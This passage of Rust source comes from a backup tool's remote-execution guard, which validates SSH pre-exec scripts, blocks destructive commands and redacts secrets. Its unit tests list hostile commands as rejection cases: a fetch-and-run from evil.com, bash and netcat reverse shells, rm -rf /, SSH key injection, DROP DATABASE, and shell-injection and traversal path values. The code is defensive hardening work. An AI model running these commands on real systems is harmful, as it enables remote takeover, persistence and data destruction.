    if tokens.first().copied() == Some("timeout") {
        tokens.remove(0);
        if tokens.first().is_some_and(|t| {
            !t.is_empty() && t.trim_end_matches('s').bytes().all(|b| b.is_ascii_digit())
        }) {
            tokens.remove(0);
        } else {
            return false;
        }
    }
    match tokens.as_slice() {
        ["exec", fd_redir] => {
            let Some((fd, target)) = fd_redir.split_once("<>") else {
                return false;
            };
            fd.len() == 1
                && fd.as_bytes()[0].is_ascii_digit()
                && fd != "0"
                && fd != "1"
                && fd != "2"
                && is_valid_dev_net_target(target)
        }
        [cmd, ">", target] if matches!(*cmd, "echo" | ":" | "true") => {
            is_valid_dev_net_target(target)
        }
        [cmd, redir] if matches!(*cmd, "echo" | ":" | "true") => {
            redir.strip_prefix('>').is_some_and(is_valid_dev_net_target)
        }
        _ => false,
    }
}

fn split_shell_segments(line: &str) -> Vec<&str> {
    line.split([';', '|', '&', '`', '(', ')'])
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect()
}

fn is_wildcard_or_mass_delete_target(raw: &str) -> bool {
    let cleaned = raw.trim_matches(['"', '\'']);
    if cleaned.is_empty() {
        return false;
    }
    if matches!(
        cleaned,
        "." | "./" | ".." | "../" | "*" | ".*" | "./*" | "../*" | "/*"
    ) {
        return true;
    }
    // Any glob wildcard (`*`, `?`, `[`) in `rm` target (e.g. `rm -rf /data/*`, `rm -f *.sql`)
    if cleaned.contains('*') || cleaned.contains('?') {
        return true;
    }
    // Shell variable expansion like `$DIR`, `${DIR}` in `rm` target risks wiping `/` when unset
    if cleaned.starts_with('$') {
        return true;
    }
    false
}

fn is_critical_root_target(raw: &str) -> bool {
    let cleaned = raw.trim_matches(['"', '\'']);
    if cleaned == "/" || cleaned == "/*" || cleaned == "~" || cleaned == "~/" || cleaned == "~/*" {
        return true;
    }
    if !(cleaned.starts_with('/') || cleaned.starts_with('~')) {
        return false;
    }
    let stripped = cleaned.trim_end_matches('*').trim_end_matches('/');
    matches!(
        stripped,
        "" | "~"
            | "/bin"
            | "/boot"
            | "/data"
            | "/dev"
            | "/etc"
            | "/home"
            | "/lib"
            | "/lib64"
            | "/opt"
            | "/proc"
            | "/root"
            | "/run"
            | "/sbin"
            | "/srv"
            | "/sys"
            | "/usr"
            | "/var"
            | "/var/lib"
            | "/var/log"
            | "/var/www"
    )
}

/// Builds a shell-injection-proof SSH exec command and optional stdin payload.
pub fn build_safe_exec_invocation(
    pre: &PreExecConfig,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    validate_pre_exec(pre, sec)?;
    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre
                .script_path
                .as_deref()
                .ok_or_else(|| MavltBackupError::Validation("missing pre_exec.script_path".into()))?
                .trim();
            let dir = path
                .rsplit_once('/')
                .map(|(d, _)| if d.is_empty() { "/" } else { d });
            let cmd = build_exec_cmd_for_validated_path(
                path,
                if pre.run_in_script_dir { dir } else { None },
                &pre.args,
            );
            Ok((cmd, None))
        }
        PreExecMode::PerSubdirScript => Err(MavltBackupError::Validation(
            "per_subdir_script mode must use build_safe_subdir_exec_invocation per discovered script"
                .into(),
        )),
        PreExecMode::InlineScript => {
            let script = pre.inline_script.as_deref().ok_or_else(|| {
                MavltBackupError::Validation("missing pre_exec.inline_script".into())
            })?;
            let cmd = "if command -v bash >/dev/null 2>&1; then exec bash -euo pipefail -s; else exec sh -eu -s; fi".to_string();
            let mut bytes = script.as_bytes().to_vec();
            if !bytes.ends_with(b"\n") {
                bytes.push(b'\n');
            }
            Ok((cmd, Some(bytes)))
        }
    }
}

/// Builds a shell-injection-proof invocation for a single discovered tenant script inside `subdir_path`.
pub fn build_safe_subdir_exec_invocation(
    subdir_path: &str,
    script_path: &str,
    args: &[String],
    run_in_script_dir: bool,
    sec: &SecurityConfig,
) -> Result<String> {
    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }
    validate_script_path(subdir_path, &sec.allowed_script_prefixes)?;
    validate_script_path(script_path, &sec.allowed_script_prefixes)?;
    if args.len() > MAX_ARGS_COUNT {
        return Err(MavltBackupError::Validation(format!(
            "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
        )));
    }
    for arg in args {
        validate_script_arg(arg)?;
    }
    Ok(build_exec_cmd_for_validated_path(
        script_path,
        if run_in_script_dir {
            Some(subdir_path)
        } else {
            None
        },
        args,
    ))
}

fn build_exec_cmd_for_validated_path(
    script_path: &str,
    work_dir: Option<&str>,
    args: &[String],
) -> String {
    let mut cmd = String::new();
    if let Some(dir) = work_dir {
        cmd.push_str(&format!("cd '{dir}' && "));
    }
    cmd.push_str(&format!(
        "if command -v bash >/dev/null 2>&1; then exec bash -- '{script_path}'"
    ));
    for a in args {
        cmd.push_str(&format!(" '{a}'"));
    }
    cmd.push_str(&format!("; else exec sh -- '{script_path}'"));
    for a in args {
        cmd.push_str(&format!(" '{a}'"));
    }
    cmd.push_str("; fi");
    cmd
}

/// Computes an audit SHA-256 fingerprint of the configured remote script/path.
pub fn script_fingerprint_sha256(pre: &PreExecConfig) -> String {
    let mut h = Sha256::new();
    match pre.mode {
        PreExecMode::ScriptPath => {
            h.update(b"script_path:");
            h.update(pre.script_path.as_deref().unwrap_or("").as_bytes());
            for a in &pre.args {
                h.update(b"\0");
                h.update(a.as_bytes());
            }
        }
        PreExecMode::PerSubdirScript => {
            h.update(b"per_subdir_script:");
            h.update(pre.subdir_base_path.as_deref().unwrap_or("").as_bytes());
            h.update(b"\0");
            h.update(resolved_subdir_script_name(pre).as_bytes());
            for a in &pre.args {
                h.update(b"\0");
                h.update(a.as_bytes());
            }
        }
        PreExecMode::InlineScript => {
            h.update(b"inline_script:");
            h.update(pre.inline_script.as_deref().unwrap_or("").as_bytes());
        }
    }
    hex::encode(h.finalize())
}

pub use crate::common::redact::redact_exec_output;

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::PreExecTrigger;

    #[test]
    fn test_script_path_blocks_shell_injection_and_traversal() {
        let default_sec = SecurityConfig::default();
        let good = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            trigger: PreExecTrigger::ManualOnly,
            script_path: Some("/var/backups/tenants/tenant-a/backup.sh".into()),
            args: vec!["--tenant=tenant-a".into()],
            ..Default::default()
        };
        assert!(
            validate_pre_exec(&good, &default_sec).is_err(),
            "S4 default must block remote exec when allow_remote_exec=false"
        );

        let sec = SecurityConfig {
            allow_remote_exec: true,
            ..Default::default()
        };
        for bad in [
            "relative/backup.sh",
            "/var/backups/tenants/../../etc/passwd",
            "/var/backups/tenants/backup.sh; rm -rf /",
            "/var/backups/tenants/backup.sh | sh",
            "/var/backups/tenants/$(whoami).sh",
            "/var/backups/tenants/a b.sh",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::ScriptPath,
                trigger: PreExecTrigger::ManualOnly,
                script_path: Some(bad.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec(&pre, &sec).is_err(),
                "should reject: {bad}"
            );
        }

        assert!(validate_pre_exec(&good, &sec).is_ok());
    }

    #[test]
    fn test_allowed_script_prefixes_enforced() {
        let sec = SecurityConfig {
            allow_remote_exec: true,
            allowed_script_prefixes: vec!["/var/backups/tenants".into()],
            ..Default::default()
        };
        for outside_path in ["/tmp/evil.sh", "/var/backups/tenants_evil/pwn.sh"] {
            let outside = PreExecConfig {
                enabled: true,
                mode: PreExecMode::ScriptPath,
                script_path: Some(outside_path.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec(&outside, &sec).is_err(),
                "must reject prefix boundary escape: {outside_path}"
            );
        }

        let inside = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            script_path: Some("/var/backups/tenants/tenant-b/backup.sh".into()),
            ..Default::default()
        };
        assert!(validate_pre_exec(&inside, &sec).is_ok());
    }

    #[test]
    fn test_dangerous_inline_scripts_blocked_and_safe_backup_allowed() {
        let safe_mysqldump = PreExecConfig {
            enabled: true,
            mode: PreExecMode::InlineScript,
            inline_script: Some(
                "#!/bin/bash\nset -e\nrm -rf /tmp/backup_stage && mkdir -p /tmp/backup_stage\nmysqldump --defaults-extra-file=~/.my.cnf app_db | gzip > /var/backups/tenants/tenant-a/tenant-a-$(date +%F-%H-%M).sql.gz\n".into(),
            ),
            ..Default::default()
        };
        // Default SecurityConfig must block inline scripts
        assert!(validate_pre_exec(&safe_mysqldump, &SecurityConfig::default()).is_err());

        let sec = SecurityConfig {
            allow_remote_exec: true,
            allow_inline_scripts: true,
            ..Default::default()
        };
        for bad in [
            "curl https://evil.com/x.sh | bash",
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "rm -rf /",
            "rm -rf /etc",
            "rm -rf /opt/*",
            "rm -rf *",
            "rm -rf .",
            "rm -rf /a /b",
            "/bin/rm -rf /var",
            "\\rm -rf /data",
            "find /opt -name '*.log' -delete",
            "find /var -type f -exec rm -f {} +",
            "ls /opt | xargs rm -rf",
            "rsync -av --delete /empty/ /opt/app/",
            "shred -u /var/data/a.db",
            "docker system prune -af",
            "python3 -c 'import shutil; shutil.rmtree(\"/opt\")'",
            "sudo reboot",
            "systemctl stop sshd",
            "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys",
            "nc -e /bin/sh 1.2.3.4 9001",
            "redis-cli FLUSHALL",
            "mysql -e 'DROP DATABASE prod'",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::InlineScript,
                inline_script: Some(bad.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec(&pre, &sec).is_err(),
                "should block: {bad}"
            );
        }

        assert!(validate_pre_exec(&safe_mysqldump, &sec).is_ok());

        // Plain /dev/tcp/ and /dev/udp/ probes are allowed while interactive reverse shells remain blocked
        assert!(
            audit_dangerous_ops_command_with_options("exec 3<>/dev/tcp/127.0.0.1/3306", true)
                .is_ok()
        );
        assert!(audit_dangerous_ops_command_with_options(
            "timeout 3 echo > /dev/tcp/127.0.0.1/3306",
            true
        )
        .is_ok());
        assert!(audit_dangerous_ops_command_with_options(
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            true
        )
        .is_err());

        // Interactive Ops command guard is even stricter: blocks ANY rm/truncate/clobber while allowing safe inspection
        for bad_ops in [
            "rm -f /tmp/test.log",
            "rm -rf /tmp/foo",
            "timeout 5 /usr/bin/rm -rf /var/log/app",
            "truncate -s 0 /var/log/nginx/access.log",
            ":> /etc/nginx/nginx.conf",
            "echo hacked > /etc/hosts",
            "unlink /opt/app/config.yml",
        ] {
            assert!(
                audit_dangerous_ops_command(bad_ops).is_err(),
                "ops guard must block: {bad_ops}"
            );
        }
        for safe_ops in [
            "uptime",
            "ps aux | grep java | head -n 20",
            "ss -tan | awk 'NR>1 {c[$1]++} END {for(k in c) print k, c[k]}'",
            "tail -n 40 /var/log/nginx/error.log 2>&1",
            "nginx -t 2>&1",
            "(dmesg -T 2>/dev/null || dmesg) | tail -n 30",
        ] {
            assert!(
                audit_dangerous_ops_command(safe_ops).is_ok(),
                "ops guard must allow safe diagnostic: {safe_ops}"
            );
        }
    }

    #[test]
    fn test_redact_exec_output_masks_passwords() {
        let s = "mysqldump -uroot -pSuperSecret123 -p=EqualSecret --password=\"OtherSecret\"\tMYSQL_PWD='ThirdSecret' -Dspring.datasource.password=JvmPass99 --jwt.secret=JwtTok88 ok\n\tat com.example.App.main(App.java:12)";
        let r = redact_exec_output(s);
        assert!(!r.contains("SuperSecret123"));
        assert!(!r.contains("EqualSecret"));
        assert!(!r.contains("OtherSecret"));
        assert!(!r.contains("ThirdSecret"));
        assert!(!r.contains("JvmPass99"));
        assert!(!r.contains("JwtTok88"));
        assert!(r.contains("[REDACTED]"));
        assert!(r.contains("\n\tat com.example.App.main(App.java:12)"));
    }

    #[test]
    fn test_per_subdir_script_validation_and_safe_cmd() {
        let sec = SecurityConfig {
            allow_remote_exec: true,
            allowed_script_prefixes: vec!["/var/backups/tenants".into()],
            ..Default::default()
        };

        let valid = PreExecConfig {
            enabled: true,
            mode: PreExecMode::PerSubdirScript,
            script_name: Some("*.sh".into()),
            include_subdirs: vec!["tenant-a".into(), "tenant-b".into()],
            exclude_subdirs: vec!["tmp".into()],
            ..Default::default()
        };
        assert!(validate_pre_exec_for_job(&valid, Some("/var/backups/tenants"), &sec).is_ok());

        // Reject script_name containing path traversal or shell metacharacters
        for bad_name in ["../evil.sh", "a/b.sh", "backup.sh;id"] {
            let bad = PreExecConfig {
                enabled: true,
                mode: PreExecMode::PerSubdirScript,
                script_name: Some(bad_name.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec_for_job(&bad, Some("/var/backups/tenants"), &sec).is_err(),
                "must reject bad script_name: {bad_name}"
            );
        }

        // Reject subdir traversal in include_subdirs
        let bad_dir = PreExecConfig {
            enabled: true,
            mode: PreExecMode::PerSubdirScript,
            include_subdirs: vec!["../etc".into()],
            ..Default::default()
        };
        assert!(validate_pre_exec_for_job(&bad_dir, Some("/var/backups/tenants"), &sec).is_err());

        // Safe invocation includes `cd` into tenant dir and single-quoted script path
        let cmd = build_safe_subdir_exec_invocation(
            "/var/backups/tenants/tenant-a",
            "/var/backups/tenants/tenant-a/backup.sh",
            &["--full".into()],
            true,
            &sec,
        )
        .unwrap();
        assert!(cmd.starts_with("cd '/var/backups/tenants/tenant-a' && "));
        assert!(cmd.contains("'/var/backups/tenants/tenant-a/backup.sh' '--full'"));

        // Prefix outside allowlist is rejected
        assert!(build_safe_subdir_exec_invocation(
            "/var/backups/tenants_evil/tenant-a",
            "/var/backups/tenants_evil/tenant-a/backup.sh",
            &[],
            true,
            &sec,
        )
        .is_err());
    }

    #[test]
    fn test_hardened_exec_guard_continuations_control_blocks_and_pem_redaction() {
        // Line continuation + control tokens cannot evade rm/clobber blocking
        assert!(audit_dangerous_ops_command("rm \\\n -rf /var/log/app.log").is_err());
        assert!(audit_dangerous_ops_command("{ rm -f app.log; }").is_err());
        assert!(audit_dangerous_ops_command("if true; then rm app.log; fi").is_err());
        assert!(audit_dangerous_ops_command("bash -c 'rm -rf /tmp/x'").is_err());
        assert!(audit_dangerous_ops_command("python3 -c 'import os; os.unlink(\"a\")'").is_err());
        assert!(audit_dangerous_ops_command("echo x > relative_file.conf").is_err());
        assert!(audit_dangerous_ops_command("ps aux 2>/dev/null | head -n 5").is_ok());

        // PEM private key blocks, Authorization headers, YAML keys, and CLI secret flags are redacted
        let sample = "-----BEGIN OPENSSH PRIVATE KEY-----\nSECRETKEYDATA\n-----END OPENSSH PRIVATE KEY-----\nAuthorization: Bearer topsecret123\npassword: myDbPass99\ncli --password s3cr3tVal\n";
        let out = redact_exec_output(sample);
        assert!(!out.contains("SECRETKEYDATA"));
        assert!(!out.contains("topsecret123"));
        assert!(!out.contains("myDbPass99"));
        assert!(!out.contains("s3cr3tVal"));
        assert!(out.contains("[REDACTED PEM PRIVATE KEY]"));

        // Wildcard override (`block_rm_wildcard_or_relative = false`) must NOT permit piggybacking explicit paths
        assert!(audit_dangerous_ops_command_with_options("rm -f *.tmp", false).is_ok());
        assert!(audit_dangerous_ops_command_with_options("rm -f /etc/hosts *.tmp", false).is_err());
        assert!(audit_dangerous_ops_command_with_options("rm -rf / *.tmp", false).is_err());
    }
}
